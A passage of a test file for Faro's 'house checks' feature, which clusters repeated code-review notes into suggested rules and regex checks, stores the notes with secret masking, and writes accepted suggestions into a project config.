  // One word is not a rule: a note with fewer than two tokens never matches on words alone.
  assert.equal(same("typo", "typo"), false);
  assert.equal(same("nit", "typo"), false);
  // ...but it matches on a code span.
  assert.equal(same("`console.log`", "`console.log`!"), true);
  // Spanish clusters with Spanish; English notes and Spanish notes about different words don't.
  assert.equal(same("Usa `log()` en vez de `console.log`", "No uses `console.log`, usa `log()`"), true);
  assert.equal(same("El dinero va en centavos enteros, nunca en decimales", "Guarda el dinero en centavos enteros, no en decimales"), true);
  assert.equal(same("El dinero va en centavos enteros", "Añade una prueba para el analizador"), false);
  assert.equal(same("Use integer cents for money", "El dinero va en centavos enteros"), false);
  // Greedy, oldest first: a note joins the cluster of the note it is closest to, or starts one.
  const notes = ["Use log() instead of console.log", "Add a test for the parser", "Don't use console.log, use log()", "Please add tests for the parser", "Rename this", "Prefer log() over console.log"];
  assert.deepEqual(H.clusterNotes(notes.map(tok)), [[0, 2, 5], [1, 3], [4]]);
  assert.deepEqual(H.clusterNotes([]), []);
  // A cluster chains: a note close to any of its notes joins it.
  const chain = ["alpha beta gamma delta", "beta gamma delta epsilon", "gamma delta epsilon zeta", "delta epsilon zeta eta"];
  assert.deepEqual(H.clusterNotes(chain.map(tok)), [[0, 1, 2, 3]]);
}

// ── A cluster becomes a suggestion: 3 notes, on 2 days or in 2 threads ──
{
  let n = 0;
  const note = (text, o = {}) => ({ path: "src/a.ts", line: ++n, note: text, excerpt: "", thread: "t1", day: "2026-11-02", ...o });
  const LOG = ["Use log() instead of console.log", "Don't use console.log here, use log()", "Please use log() instead of console.log"];
  const logs = (...over) => LOG.map((text, i) => note(text, over[i] ?? {}));

  // Three alike notes on one day in one thread are one afternoon, not a habit.
  assert.equal(H.suggest(logs()), null);
  // On two days.
  const days = H.suggest(logs({ day: "2026-11-02" }, { day: "2026-11-03" }, { day: "2026-11-03" }));
  assert.ok(days);
  assert.equal(days.count, 3);
  assert.equal(days.days, 2);
  assert.equal(days.threads, 1);
  // In two threads on one day.
  const threads = H.suggest(logs({ thread: "a" }, { thread: "b" }, { thread: "b" }));
  assert.equal(threads.threads, 2);
  assert.equal(threads.days, 1);
  // Notes with no thread (written in a plain folder) count a day, not a thread.
  assert.equal(H.suggest(logs({ thread: "" }, { thread: "" }, { thread: "" })), null);
  assert.equal(H.suggest(logs({ thread: "" }, { thread: "", day: "2026-11-04" }, { thread: "" })).threads, 0);
  // Two notes are not enough, and two clusters of two are not one of four.
  assert.equal(H.suggest(logs({ day: "2026-11-02" }, { day: "2026-11-03" }, { day: "2026-11-04" }).slice(0, 2)), null);
  const two = [...logs({ day: "2026-11-02" }, { day: "2026-11-03" }).slice(0, 2), note("Add a test for the parser", { day: "2026-11-02" }), note("Please add tests for the parser", { day: "2026-11-05" })];
  assert.equal(H.suggest(two), null);
  // Notes that don't cluster never make one, however many.
  const scatter = ["Rename this", "Move this to utils", "Why is this async?", "Needs a docstring", "Handle the null case", "Spelling"].map((t, i) => note(t, { day: `2026-11-0${i + 1}`, thread: `t${i}` }));
  assert.equal(H.suggest(scatter), null);

  // The last 200 notes only: a habit that ended before them is not one.
  const old = Array.from({ length: 4 }, (_, i) => note(LOG[i % 3], { day: `2026-10-0${i + 1}`, thread: `old${i}` }));
  const filler = Array.from({ length: 200 }, (_, i) => note(`unrelated remark number ${i} about topic${i} thing${i}`, { day: "2026-11-02" }));
  assert.equal(H.suggest([...old, ...filler]), null, "pushed out of the last 200");
  assert.ok(H.suggest([...old, ...filler.slice(0, 190)]), "still inside them");

  // The suggestion: the most representative note, one sentence, with the count.
  const s = H.suggest(logs({ day: "2026-11-02" }, { day: "2026-11-03" }, { day: "2026-11-04" }));
  assert.equal(s.rule, "Please use log() instead of console.log", "the note the others are closest to, with the most to it");
  assert.equal(s.count, 3);
  assert.deepEqual(s.examples.map((e) => e.line), [n, n - 1, n - 2], "where it was written last, newest first");
  assert.deepEqual(s.examples.map((e) => e.path), ["src/a.ts", "src/a.ts", "src/a.ts"]);
  assert.equal(s.check, null, "no code in backticks, no check");
  assert.ok(s.key.length > 0 && s.key.length <= 300);
  assert.equal(typeof s.key, "string");

  // The sentence: the first one, with a capital, no full stop, at most 160 characters, code never cut, secrets masked.
  assert.equal(H.sentenceOf("use log() instead of console.log. We have a logger for that."), "Use log() instead of console.log");
  assert.equal(H.sentenceOf("Use `a.b. c` here. Then more."), "Use `a.b. c` here");
  assert.equal(H.sentenceOf("Why not `Money.of(5)`? It is safer."), "Why not `Money.of(5)`?");
  assert.equal(H.sentenceOf("  two\n lines\tof   text  "), "Two lines of text");
  assert.equal(H.sentenceOf("Done!!!"), "Done");
  assert.equal(H.sentenceOf("`console.log` is banned"), "`console.log` is banned");
  assert.equal(H.sentenceOf("See version 1.2.3 for details"), "See version 1.2.3 for details", "dots inside a word aren't the end of a sentence");
  const long = H.sentenceOf(`Always ${"remember to write a much clearer explanation of this ".repeat(8)}end.`);
  assert.ok(long.length <= 160 && long.endsWith("\u2026"), long);
  assert.ok(!H.sentenceOf(`Never commit ${FAKE_KEY} again`).includes("abcdefghij"));
  assert.equal(H.sentenceOf(""), "");

  // A proposed check: the shared code span, as an escaped literal, for the folder the noted files share.
  const logNotes = [
    note("Use `log()` instead of `console.log`.", { day: "2026-11-02", thread: "a", path: "src/ui/a.tsx", excerpt: 'console.log("a")' }),
    note("Don't use `console.log` here, use `log()`", { day: "2026-11-03", thread: "b", path: "src/ui/b.tsx", excerpt: "console.log(x)" }),
    note("please use `log()` instead of `console.log`", { day: "2026-11-03", thread: "b", path: "src/ui/deep/c.tsx", excerpt: "  console.log('c')" }),
    note("Again: `console.log` goes through `log()`", { day: "2026-11-04", thread: "c", path: "src/ui/d.tsx", excerpt: "console.log(d)" }),
  ];
  const withCheck = H.suggest(logNotes);
  assert.equal(withCheck.count, 4);
  assert.equal(withCheck.days, 3);
  assert.equal(withCheck.threads, 3);
  assert.ok(withCheck.rule.includes("`log()`") && withCheck.rule.includes("`console.log`"), withCheck.rule);
  assert.deepEqual(withCheck.check, { name: "Avoid console.log", pattern: "console\\.log", paths: ["src/ui/**"], message: withCheck.rule });
  // What it writes is a check Faro would run, and finds the lines it should.
  assert.equal(H.readChecks([{ ...withCheck.check }], []).length, 1);
  assert.ok(H.compilePattern(withCheck.check.pattern).test("  console.log(1)"));
  assert.equal(H.compilePattern(withCheck.check.pattern).test("consoleXlog"), false, "the dot is a dot");
  // The span with the thing to write instead (log()) isn't the one proposed; the excerpt says which line it was about.
  assert.ok(!withCheck.check.pattern.includes("log\\(\\)"));
  // Special characters are escaped whole, and the result passes the guard.
  const tricky = ["`foo.bar(a+b)[0]`", "`$x*y|z?`", "`a\\b{2}`", "`^x$`"];
  for (const span of tricky) {
    const text = span.slice(1, -1);
    const rows = [0, 1, 2].map((i) => note(`Never write ${span} like that`, { day: `2026-11-0${i + 1}`, path: "src/a.ts", excerpt: `x = ${text};` }));
    const got = H.suggest(rows);
    assert.ok(got.check, span);
    assert.equal(new RegExp(got.check.pattern).test(`x = ${text};`), true, span);
    assert.equal(new RegExp(got.check.pattern).exec(`pre ${text} post`)[0], text, span);
    assert.deepEqual(H.checkPattern(got.check.pattern), { ok: true }, span);
  }
  // No excerpt to go by and no words that say "avoid": a shared span is taken as the thing to avoid.
  const bare = [0, 1, 2].map((i) => note(`Careful with \`legacyFetch\` in here ${"!".repeat(i)}`, { day: `2026-11-0${i + 1}` }));
  assert.equal(H.suggest(bare).check.pattern, "legacyFetch");
  // Notes about what to use, on lines that don't have it: that is the replacement, and no check is proposed.
  const use = [0, 1, 2].map((i) => note(`Use \`Money\` for prices, again`, { day: `2026-11-0${i + 1}`, excerpt: "const price = 100 * qty;" }));
  assert.equal(H.suggest(use).check, null);
  assert.ok(H.suggest(use).rule.includes("`Money`"));
  // The words before a span can say it too: no excerpt needed.
  const words = ["Don't use `lodash` here", "Never import `lodash` in the client", "Avoid `lodash`, it is heavy"].map((t, i) => note(t, { day: `2026-11-0${i + 1}` }));
  assert.equal(H.suggest(words).check.pattern, "lodash");
  const spanish = ["No uses `moment` aquí", "Evita `moment` en el cliente", "Nunca `moment`, es pesado"].map((t, i) => note(t, { day: `2026-11-0${i + 1}` }));
  assert.equal(H.suggest(spanish).check.pattern, "moment");
  assert.equal(H.suggest(spanish).check.name, "Avoid moment");
  // The span has to be in most of the notes (at least 3, and 60% of the cluster).
  const heavy = (span) => [
    note(`Please avoid heavy bundle imports ${span[0] ?? ""}`, { day: "2026-11-01" }),
    note(`Please avoid heavy bundle imports ${span[1] ?? ""} here`, { day: "2026-11-02" }),
    note(`Please avoid heavy bundle imports ${span[2] ?? ""}`, { day: "2026-11-03" }),
    note("avoid heavy bundle imports please", { day: "2026-11-04" }),
    note("Avoid heavy bundle imports again", { day: "2026-11-05" }),
  ];
  const fewSpans = heavy(["`lodash`", "`lodash`"]);
  assert.equal(H.suggest(fewSpans).count, 5, "all five are one note");
  assert.equal(H.suggest(fewSpans).check, null, "the span is in two of five");
  assert.equal(H.suggest(heavy(["`lodash`", "`lodash`", "`lodash`"])).check.pattern, "lodash", "three of five");
  // Spans that say nothing: too short, a file path, punctuation.
  for (const span of ["`x`", "`id`", "`src/log.ts`", "`::`", "`---`"]) {
    const rows = [0, 1, 2].map((i) => note(`Never mention ${span} like that`, { day: `2026-11-0${i + 1}` }));
    assert.equal(H.suggest(rows)?.check ?? null, null, span);
  }
  assert.equal(H.suggest([0, 1, 2].map((i) => note(`Never mention \`${"x".repeat(51)}\` like that`, { day: `2026-11-0${i + 1}` }))).check, null, "a span over 50 characters");

  // The folder: what all the noted files share; nothing when they share none.
  assert.deepEqual(H.commonPaths(["src/ui/a.tsx", "src/ui/deep/b.tsx", "src/ui/c.tsx"]), ["src/ui/**"]);
  assert.deepEqual(H.commonPaths(["src/ui/a.tsx", "src/api/b.ts"]), ["src/**"]);
  assert.deepEqual(H.commonPaths(["src/a.ts", "lib/b.ts"]), []);
  assert.deepEqual(H.commonPaths(["a.ts", "b.ts"]), []);
  assert.deepEqual(H.commonPaths(["src\\ui\\a.tsx", "./src/ui/b.tsx"]), ["src/ui/**"]);
  assert.deepEqual(H.commonPaths(["src/a.ts"]), ["src/**"]);
  assert.deepEqual(H.commonPaths([]), []);
  assert.deepEqual(H.commonPaths(["packages/app/src/a.ts", "packages/app/src/b.ts"], "packages/app"), ["src/**"], "from the project's own folder");
  assert.deepEqual(H.commonPaths(["packages/app/src/a.ts", "other/b.ts"], "packages/app"), []);
  assert.deepEqual(H.commonPaths(["src/{x}/a.ts"]), [], "a folder named like a glob");
  assert.deepEqual(H.commonPaths([`${"d/".repeat(120)}a.ts`]), [], "a glob over 200 characters");
  assert.deepEqual(H.suggest(logNotes.map((x) => ({ ...x, path: "src/a.ts" }))).check.paths, ["src/**"]);
  assert.deepEqual(H.suggest(logNotes.map((x, i) => ({ ...x, path: i % 2 ? "lib/x.ts" : "src/y.ts" }))).check.paths, [], "no shared folder: every file");

  // What the config already has isn't suggested again.
  const rules = H.suggest(logNotes, { rules: ["Use log() instead of console.log."] });
  assert.equal(rules, null, "the same rule is there already");
  assert.equal(H.suggest(logNotes, { rules: ["Always write tests first"] }).count, 4);
  assert.equal(H.suggest(logNotes, { checks: [{ name: "Mine", pattern: "console\\.log" }] }).check, null, "the check is there; the rule is still new");
  assert.equal(H.suggest(logNotes, { checks: [{ name: "Mine", pattern: "console\\.log" }] }).count, 4);
  assert.equal(H.suggest(logNotes, { checks: [{ name: "Avoid console.log", pattern: "other" }] }).check.name, "Avoid console.log (2)", "a name taken");
  assert.deepEqual(H.suggest(logNotes, { prefix: "src" }).check.paths, ["ui/**"], "from the project's own folder");

  // Dismissed or accepted: never again, even as more notes of the same kind come in.
  assert.equal(H.suggest(logNotes, { done: [withCheck.key] }), null);
  const more = [...logNotes, note("Use `log()` instead of `console.log` please", { day: "2026-11-09", thread: "z", path: "src/ui/e.tsx", excerpt: "console.log(e)" }), note("`console.log` again", { day: "2026-11-10", thread: "y", path: "src/ui/f.tsx", excerpt: "console.log(f)" })];
  const grown = H.suggest(more);
  assert.equal(grown.count, 6);
  assert.equal(H.suggest(more, { done: [withCheck.key] }), null, "the same rule with more notes");
  assert.equal(H.suggest(more, { done: ["something else entirely"] }).count, 6);
  assert.equal(H.sameKey(withCheck.key, grown.key), true);
  assert.equal(H.sameKey("a b c", "a b c"), true);
  assert.equal(H.sameKey("alpha beta gamma delta", "alpha beta gamma epsilon"), true, "mostly the same words");
  assert.equal(H.sameKey("alpha beta", "gamma delta"), false);
  assert.equal(H.sameKey("`console.log` log", "`console.log` other words"), true, "the same code span");
  assert.equal(H.sameKey("alpha `x y` beta", "gamma `x y` delta"), true);
  // Answering one leaves the next in line: the second cluster comes up.
  const tests = [0, 1, 2].map((i) => note(["Add a test for the parser", "Please add tests for the parser", "Parser needs a test"][i], { day: `2026-11-0${i + 1}`, path: "src/parse.ts" }));
  const both = [...logNotes, ...tests];
  const first = H.suggest(both);
  assert.equal(first.count, 4, "the bigger one first");
  const next = H.suggest(both, { done: [first.key] });
  assert.equal(next.count, 3);
  assert.ok(/test/i.test(next.rule), next.rule);
  assert.equal(H.suggest(both, { done: [first.key, next.key] }), null);
  // Equal sizes: the newer first.
  const pair = H.suggest([...logNotes.slice(0, 3), ...tests]);
  assert.ok(/test/i.test(pair.rule), "newer");
}

// ── The notes file: caps, redaction, one line each ──
{
  const S = await load("/server/house.ts");
  const dir = await realpath(await mkdtemp(join(tmpdir(), "faro-house-store-")));
  const file = join(dir, "sub", "faro-house.jsonl");
  const ctx = (day = "2026-11-02", thread = "t1") => ({ thread, day, at: `${day}T10:00:00.000Z` });
  const incoming = (n, tag = "note") => Array.from({ length: n }, (_, i) => ({ path: "src/a.ts", line: i + 1, note: `${tag} ${i}`, excerpt: "" }));
  try {
    // cleanNote: masked, cut, one line, the path with slashes; nothing in it means no note.
    const cleaned = H.cleanNote({ path: ".\\src\\a.ts", line: 12, note: `  never commit ${FAKE_KEY}\n  ever  `, excerpt: `const k = "${FAKE_KEY}";` });
    assert.equal(cleaned.path, "src/a.ts");
    assert.equal(cleaned.line, 12);
    assert.ok(!cleaned.note.includes("abcdefghij") && /\[key\]/.test(cleaned.note), cleaned.note);
    assert.ok(!cleaned.excerpt.includes("abcdefghij"));
    assert.ok(!/[\n\t]/.test(cleaned.note));
    assert.equal(H.cleanNote({ path: "a", line: 1, note: "word ".repeat(200), excerpt: "line ".repeat(200) }).note.length, H.MAX_NOTE);
    assert.equal(H.cleanNote({ path: "a", line: 1, note: "x", excerpt: "line ".repeat(200) }).excerpt.length, H.MAX_EXCERPT);
    assert.equal(H.cleanNote({ path: "a", line: 1, note: "   " }), null);
    assert.equal(H.cleanNote({ path: "a", line: 1, note: 5 }), null);
    assert.equal(H.cleanNote({ path: "a", line: 0, note: "x" }).line, null);
    assert.equal(H.cleanNote({ path: "a", line: 1.5, note: "x" }).line, null);
    assert.equal(H.cleanNote({ path: "a", line: null, note: "x" }).line, null);
    assert.equal(H.cleanNote({ note: "x" }).path, "");
    assert.equal(H.dayOf(new Date(2026, 10, 2, 23, 59)), "2026-11-02");
    assert.equal(H.dayOf(new Date(2026, 0, 9, 0, 1)), "2026-01-09");

    const store = new S.HouseStore();
    store.enable(file);
    // The notes are kept with their thread and day, redacted; the file has one line each.
    assert.equal(await store.add("repo-a", [H.cleanNote({ path: "src/a.ts", line: 3, note: `Use the logger, not ${FAKE_KEY}`, excerpt: "" }), H.cleanNote({ path: "src/b.ts", line: 4, note: "Use the logger", excerpt: "x" })], ctx("2026-11-02", "agent-1")), 2);
    await store.flush();
    let text = await readFile(file, "utf8");
    assert.ok(!text.includes(FAKE_KEY) && !text.includes("abcdefghij1234567890"), "the key never reaches the disk");
    assert.ok(text.includes("[key]"));
    const lines = text.trim().split("\n");
    assert.equal(lines.length, 2);
    assert.deepEqual(JSON.parse(lines[1]), { t: "note", repo: "repo-a", path: "src/b.ts", line: 4, note: "Use the logger", excerpt: "x", thread: "agent-1", day: "2026-11-02", at: "2026-11-02T10:00:00.000Z" });
    // The same note on the same line, thread and day is kept once.
    assert.equal(await store.add("repo-a", [{ path: "src/b.ts", line: 4, note: "Use the logger", excerpt: "x" }], ctx("2026-11-02", "agent-1")), 0);
    assert.equal(await store.add("repo-a", [{ path: "src/b.ts", line: 4, note: "Use the logger", excerpt: "x" }], ctx("2026-11-03", "agent-1")), 1, "another day is another note");
    assert.equal(await store.add("repo-a", [{ path: "src/c.ts", line: 1, note: "twice", excerpt: "" }, { path: "src/c.ts", line: 1, note: "twice", excerpt: "" }], ctx()), 1, "twice in one batch");
    assert.equal(await store.add("repo-a", [], ctx()), 0);
    // After a restart: the same notes from the file; garbage and a hand edit are skipped.
    await store.flush();
    text = await readFile(file, "utf8");
    const again = new S.HouseStore();
    again.enable(file);
    assert.deepEqual((await again.notesOf("repo-a")).map((n) => n.note), ["Use the logger, not [key]", "Use the logger", "Use the logger", "twice"]);
    assert.deepEqual(await again.notesOf("repo-b"), []);
    // A load already in flight when the store switches files must not restore the old file's notes.
    const switched = new S.HouseStore();
    switched.enable(file);
    const oldLoad = switched.notesOf("repo-a");
    switched.enable(null);
    await oldLoad;
    assert.deepEqual(await switched.notesOf("repo-a"), []);
    await writeFile(file, `${text}not json\n{"t":"note","repo":"r","note":"no day"}\n[1]\n\n{"t":"note","repo":"repo-c","path":"p","line":2,"note":"kept","excerpt":"","thread":"","day":"2026-11-05","at":""}\n`);
    const hand = new S.HouseStore();
    hand.enable(file);
    assert.deepEqual((await hand.notesOf("repo-c")).map((n) => n.note), ["kept"]);
    assert.equal((await hand.notesOf("repo-a")).length, 4);
    assert.deepEqual(await hand.notesOf("r"), []);

    // 200 per repository: the newest stay.
    const per = new S.HouseStore();
    per.enable(file);
    await rm(file, { force: true });
    for (let k = 0; k < 3; k++) await per.add("big", incoming(100, `batch${k}`), ctx(`2026-11-0${k + 1}`));
    const kept = await per.notesOf("big");
    assert.equal(kept.length, 200);
    assert.equal(kept[0].note, "batch1 0", "the oldest 100 went");
    assert.equal(kept[199].note, "batch2 99");
    // 4,000 in all: the oldest of any repository go.
    for (let r = 0; r < 21; r++) await per.add(`repo-${r}`, incoming(200, `r${r}`), ctx());
    await per.flush();
    const onDisk = (await readFile(file, "utf8")).trim().split("\n");
    assert.equal(onDisk.length, 4000);
    assert.equal((await per.notesOf("big")).length, 0, "the oldest repository's notes went first");
    assert.equal((await per.notesOf("repo-0")).length, 0, "then the next");
    assert.equal((await per.notesOf("repo-1")).length, 200, "the rest are whole");
    assert.equal((await per.notesOf("repo-20")).length, 200);
    // A file over the limits (an old Faro, a hand edit) is cut to them when read.
    const over = Array.from({ length: 450 }, (_, i) => H.noteLine({ repo: "x", path: "p", line: i + 1, note: `n${i}`, excerpt: "", thread: "", day: "2026-11-01", at: "" })).join("\n");
    await writeFile(file, `${over}\n`);
    const cut = new S.HouseStore();
    cut.enable(file);
    const got = await cut.notesOf("x");
    assert.equal(got.length, 200);
    assert.equal(got[0].note, "n250");
    // Written whole, never half: no temp files are left behind, and the file reads back.
    await per.flush();
    assert.deepEqual((await readdir(dirname(file))).filter((f) => f !== "faro-house.jsonl"), []);

    // Dismissed and accepted suggestions are kept too, per repository, newest 100.
    const done = new S.HouseStore();
    await rm(file, { force: true });
    done.enable(file);
    await done.markDone("repo-a", "alpha beta", "dismissed", "2026-11-02T00:00:00.000Z");
    await done.markDone("repo-a", `key ${FAKE_KEY}`, "accepted");
    await done.markDone("repo-b", "gamma", "dismissed");
    await done.markDone("repo-a", "alpha beta", "dismissed");
    await done.flush();
    const reread = new S.HouseStore();
    reread.enable(file);
    const keys = await reread.doneKeys("repo-a");
    assert.equal(keys.length, 2, "answered twice is one");
    assert.ok(keys.includes("alpha beta") && keys.some((k) => k.includes("[key]")));
    assert.ok(!(await readFile(file, "utf8")).includes("abcdefghij1234567890"));
    assert.deepEqual(await reread.doneKeys("repo-b"), ["gamma"]);
    for (let i = 0; i < 130; i++) await done.markDone("repo-z", `key number ${i}`, "dismissed");
    assert.equal((await done.doneKeys("repo-z")).length, H.DONE_PER_REPO);
    // Notes and answers share one file, in order, and each kind survives the other.
    await done.add("repo-a", incoming(2), ctx());
    await done.flush();
    const both = new S.HouseStore();
    both.enable(file);
    assert.equal((await both.notesOf("repo-a")).length, 2);
    assert.equal((await both.doneKeys("repo-a")).length, 2);

    // Memory only until it is told where to keep them.
    const loose = new S.HouseStore();
    assert.equal(await loose.add("r", incoming(2), ctx()), 2);
    await loose.flush();
    assert.equal((await loose.notesOf("r")).length, 2);
    assert.equal(loose.path, "");
  } finally {
    await rm(dir, { recursive: true, force: true, maxRetries: 3, retryDelay: 100 });
  }
  // The pure parts alone.
  const rows = Array.from({ length: 10 }, (_, i) => ({ repo: i % 2 ? "a" : "b", i }));
  assert.deepEqual(H.capNewest(rows, 3, 100).map((r) => r.i), [4, 5, 6, 7, 8, 9].filter((i) => i >= 4));
  assert.deepEqual(H.capNewest(rows, 100, 4).map((r) => r.i), [6, 7, 8, 9]);
  assert.deepEqual(H.capNewest([], 3, 3), []);
  const parsed = H.parseStore(`${H.noteLine({ repo: "a", path: "p", line: 1, note: "hello", excerpt: "e", thread: "t", day: "2026-11-01", at: "x" })}\n${H.doneLine({ repo: "a", key: "k", how: "accepted", at: "y" })}\n`);
  assert.equal(parsed.notes.length, 1);
  assert.deepEqual(parsed.done, [{ repo: "a", key: "k", how: "accepted", at: "y" }]);
  assert.deepEqual(H.parseStore('{"t":"done","repo":"a","key":"k","how":"other"}'), { notes: [], done: [] });
}

// ── Writing an accepted suggestion into the config ──
{
  const add = { rule: "Use log() instead of console.log", check: { name: "Avoid console.log", pattern: "console\\.log", paths: ["src/ui/**"], message: "Use log() instead of console.log" } };
  // A config that isn't there yet: just what was accepted, two-space indented.
  const made = H.addToConfig(null, add);
  assert.equal(made.ok, true);
  assert.equal(made.rule, true);
  assert.equal(made.check, true);
  assert.equal(made.text, `${JSON.stringify({ rules: [add.rule], checks: [{ name: "Avoid console.log", pattern: "console\\.log", paths: ["src/ui/**"], message: add.rule }] }, null, 2)}\n`);
  assert.match(made.text, /^\{\n {2}"rules": \[\n {4}"Use log\(\)/);
  // The rule alone.
  const ruleOnly = H.addToConfig(null, { rule: add.rule, check: null });
  assert.deepEqual(JSON.parse(ruleOnly.text), { rules: [add.rule] });
  assert.equal(ruleOnly.check, false);
  // The rest of the file stays: the same keys in the same order, other values untouched, whatever the indentation was.
  const before = '{\n    "check": "npm test",\n    "snippets": [{"label": "Notes", "text": "Write notes", "steer": false}],\n    "rules": ["Be kind"],\n    "route": {"workhorses": ["a/*"]},\n    "unknown": {"x": [1, 2, 3]}\n}\n';
  const kept = H.addToConfig(before, add);
  assert.deepEqual(Object.keys(JSON.parse(kept.text)), ["check", "snippets", "rules", "route", "unknown", "checks"], "key order");
  assert.deepEqual(JSON.parse(kept.text).rules, ["Be kind", add.rule]);
  assert.deepEqual(JSON.parse(kept.text).unknown, { x: [1, 2, 3] });
  assert.deepEqual(JSON.parse(kept.text).snippets, JSON.parse(before).snippets);
  assert.match(kept.text, /\n {2}"check": "npm test",/, "two-space indentation");
  assert.ok(kept.text.endsWith("}\n"));
  // No rules key yet: it comes after the others.
  assert.deepEqual(Object.keys(JSON.parse(H.addToConfig('{"check":"x"}', { rule: "R", check: null }).text)), ["check", "rules"]);
  assert.deepEqual(Object.keys(JSON.parse(H.addToConfig('{"rules":["a"],"check":"x"}', add).text)), ["rules", "check", "checks"]);
  // Already there: not added twice, and it says so.
  const dup = H.addToConfig(`{"rules":["use LOG() instead of console.log "]}`, { rule: add.rule, check: null });
  assert.equal(dup.ok, true);
  assert.equal(dup.rule, false);
  assert.deepEqual(JSON.parse(dup.text).rules, ["use LOG() instead of console.log "]);
  const samePattern = H.addToConfig(JSON.stringify({ checks: [{ name: "Mine", pattern: "console\\.log" }] }), add);
  assert.equal(samePattern.check, false);
  assert.equal(samePattern.rule, true);
  assert.equal(JSON.parse(samePattern.text).checks.length, 1);
  // A name taken by another check gets a number.
  const taken = H.addToConfig(JSON.stringify({ checks: [{ name: "avoid console.log", pattern: "other\\d" }] }), add);
  assert.deepEqual(JSON.parse(taken.text).checks.map((c) => c.name), ["avoid console.log", "Avoid console.log (2)"]);
  // The check with no folder has no paths key, and none with no message.
  const bare = JSON.parse(H.addToConfig(null, { rule: "R", check: { name: "N", pattern: "wordx", paths: [], message: "" } }).text);
  assert.deepEqual(bare.checks, [{ name: "N", pattern: "wordx" }]);
  // What is written reads back as a rule and a check Faro runs.
  const cfg = parseProjectConfig(kept.text);
  assert.deepEqual(cfg.rules, ["Be kind", add.rule]);
  assert.equal(cfg.checks.length, 1);
  assert.deepEqual(cfg.refused, []);
  assert.equal(cfg.check, "npm test");
  // Never over a file that isn't valid JSON or isn't an object; never a list that isn't one.
  for (const text of ["{ not json", "", "// comment\n{}", '{"rules": [}', "[1,2]", "null", '"text"', "42"]) {
    const r = H.addToConfig(text, add);
    assert.equal(r.ok, false, text);
    assert.match(r.why, /^That file isn't (?:valid JSON|a JSON object); Faro won't write over it\.$/, text);
  }
  assert.equal(H.addToConfig('{"rules":"one"}', add).ok, false);
  assert.match(H.addToConfig('{"rules":{"a":1}}', add).why, /"rules" in that file isn't a list/);
  assert.match(H.addToConfig('{"checks":"one"}', add).why, /"checks" in that file isn't a list/);
  assert.equal(H.addToConfig('{"checks":"one"}', { rule: "R", check: null }).ok, true, "checks isn't touched when no check is added");
  // Faro reads 20 rules and 20 checks: one more would be ignored, so it says so instead.
  const twenty = JSON.stringify({ rules: Array.from({ length: 20 }, (_, i) => `rule ${i}`) });
  assert.match(H.addToConfig(twenty, add).why, /already has 20 rules/);
  assert.equal(H.addToConfig(twenty, { rule: "rule 3", check: null }).ok, true, "a rule that is there needs no room");
  const twentyChecks = JSON.stringify({ checks: Array.from({ length: 20 }, (_, i) => ({ name: `c${i}`, pattern: `word${i}x` })) });
  assert.match(H.addToConfig(twentyChecks, add).why, /already has 20 checks/);
  assert.equal(H.addToConfig(twentyChecks, { rule: "R", check: null }).ok, true);
  // A check Faro would refuse isn't written.
  assert.match(H.addToConfig(null, { rule: "R", check: { name: "N", pattern: "(a+)+", paths: [], message: "" } }).why, /isn't one Faro can run/);
  assert.match(H.addToConfig(null, { rule: " ", check: null }).why, /no rule/);
}

// ── Wired as the other cards are ──
{
  const C2 = await load("/shared/house-contracts.ts");
  assert.deepEqual([C2.houseRead.name, C2.houseNote.name, C2.houseTell.name, C2.houseAccept.name, C2.houseDismiss.name], ["faro.house.read", "faro.house.note", "faro.house.tell", "faro.house.accept", "faro.house.dismiss"]);
  // The setting is on unless you turn it off.
  assert.equal(C.faroSettings.schema.parse({}).houseChecks, true);
  assert.equal(C.faroSettings.schema.parse({ houseChecks: false }).houseChecks, false);
  // A review's notes: 30 at most, 600 characters each, and the path and day are the daemon's.
  const note = { path: "src/a.ts", line: 3, note: "x", excerpt: "" };
  assert.ok(C2.houseNote.input.safeParse({ cwd: "/p", notes: Array.from({ length: 30 }, () => note) }).success);
  assert.ok(!C2.houseNote.input.safeParse({ cwd: "/p", notes: Array.from({ length: 31 }, () => note) }).success);
  assert.ok(C2.houseNote.input.safeParse({ cwd: "/p", agentId: "a1", notes: [{ ...note, note: "x".repeat(600) }] }).success);
  assert.ok(!C2.houseNote.input.safeParse({ cwd: "/p", notes: [{ ...note, note: "x".repeat(601) }] }).success);
  assert.ok(C2.houseNote.input.safeParse({ cwd: "/p", notes: [{ ...note, line: null }] }).success);
  assert.ok(!C2.houseAccept.input.safeParse({ cwd: "/p", key: "k" }).success, "withCheck is said either way");
  // The words of the card and of the daemon's messages are translated, with the same placeholders.
  // 1.23: main.ts is a barrel; the wire lives in server/plugin/wires.ts and the note in server/hooks/open.ts.
  const index = (await Promise.all(["main.ts", "plugin/wires.ts", "hooks/open.ts"].map((f) => readFile(join(root, "server", ...f.split("/")), "utf8")))).join("\n");
  assert.match(index, /const house = registerHouse\(server, \{ values, file: join\(ctx\.faroHome, "faro-house\.jsonl"\) \}\);/);
  // 1.21: read while the open hook's other reads run, and put in its place in the prompt.
  assert.match(index, /const houseP = current\?\.houseChecks\s*\? repoP\.then\(\(repo\) => wires\.house\.note\(\{ cwd: request\.cwd, role, kind, plainChat, checks: repo\?\.checks \}\)\)/);
  assert.match(index, /const house = await houseP;\s*if \(house\) extra\.push\(house\);/);
  assert.match(index, /house\.dispose\(\);/);
  for (const file of ["shared/house.ts", "server/house.ts", "shared/house-contracts.ts", "client/house.tsx", "client/settings-house.tsx"]) {
    const text = await readFile(join(root, file), "utf8");
    assert.doesNotMatch(text, /\bfetch\(|node:https?|node:net|XMLHttpRequest|WebSocket|npx |npm install/, `${file} reaches nowhere`);
  }
  const clientText = await readFile(join(root, "client/house.tsx"), "utf8");
  for (const m of clientText.matchAll(/\bt\(\s*"((?:[^"\\]|\\.)*)"/g)) assert.ok(JSON.parse(`"${m[1]}"`) in ES, `translated: ${m[1]}`);
  const settingsText = await readFile(join(root, "client/settings-house.tsx"), "utf8");
  for (const m of settingsText.matchAll(/\bt\(\s*"((?:[^"\\]|\\.)*)"/g)) assert.ok(JSON.parse(`"${m[1]}"`) in ES, `translated: ${m[1]}`);
  for (const en of ["That suggestion has changed. Look at the card again.", "Nothing to send: no added line breaks a house rule.", "The agent already has this list.", "Added to .faro/config.json and trusted it.", "That file isn't valid JSON; Faro won't write over it."]) assert.ok(ES[en], en);
  for (const [en, es] of Object.entries(ES)) assert.deepEqual((es.match(/\{\w+\}/g) ?? []).sort(), (en.match(/\{\w+\}/g) ?? []).sort(), en);
  // Every message the daemon can give for adding to the config is translated: the ones written in the code are the ones listed here.
  const repofiles = await readFile(join(root, "server/repofiles.ts"), "utf8");
